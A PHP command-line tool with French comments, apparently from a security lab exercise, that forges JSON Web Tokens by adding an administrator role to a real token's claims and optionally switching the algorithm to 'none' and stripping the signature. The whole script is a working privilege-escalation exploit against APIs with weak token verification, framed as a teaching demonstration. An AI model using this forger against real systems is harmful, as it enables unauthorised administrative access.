<?php

declare(strict_types=1);

/*
 * Outil du volet attaque : fabrique un jeton MODIFIÉ à partir d'un vrai jeton.
 *
 * À n'employer que contre vos propres API de TP (ports 8001 et 8002).
 *
 *   php forger-jeton.php <jeton> --role administrateur
 *       ajoute un rôle au contenu, en gardant l'ancienne signature
 *
 *   php forger-jeton.php <jeton> --role administrateur --sans-signature
 *       ajoute le rôle, annonce l'algorithme « none » et retire la signature
 *
 * L'outil n'a besoin d'aucun secret : c'est tout l'intérêt de la démonstration.
 * Lire et réécrire un jeton est à la portée de tous ; seule la SIGNATURE est
 * hors d'atteinte.
 */

function encoder(string $octets): string
{
    return rtrim(strtr(base64_encode($octets), '+/', '-_'), '=');
}

function decoder(string $texte): string
{
    return (string) base64_decode(strtr($texte, '-_', '+/'));
}

$arguments = array_slice($argv, 1);
$jeton = $arguments[0] ?? '';
$parties = explode('.', trim($jeton));

if (count($parties) !== 3) {
    fwrite(STDERR, "Usage : php forger-jeton.php <jeton> [--role <nom>] [--sans-signature]\n");
    exit(1);
}

$enTete = json_decode(decoder($parties[0]), true);
$contenu = json_decode(decoder($parties[1]), true);
$signature = $parties[2];

// --role <nom> : on ajoute le rôle à ceux que porte déjà le jeton.
$position = array_search('--role', $arguments, true);
$role = ($position === false) ? null : ($arguments[$position + 1] ?? null);
if ($role !== null) {
    $contenu['realm_access']['roles'][] = $role;
}

// --sans-signature : on déclare qu'il n'y a pas de signature à vérifier.
if (in_array('--sans-signature', $arguments, true)) {
    $enTete['alg'] = 'none';
    $signature = '';
}

$options = JSON_UNESCAPED_SLASHES | JSON_UNESCAPED_UNICODE;
echo encoder(json_encode($enTete, $options)) . '.' . encoder(json_encode($contenu, $options)) . '.' . $signature, "\n";
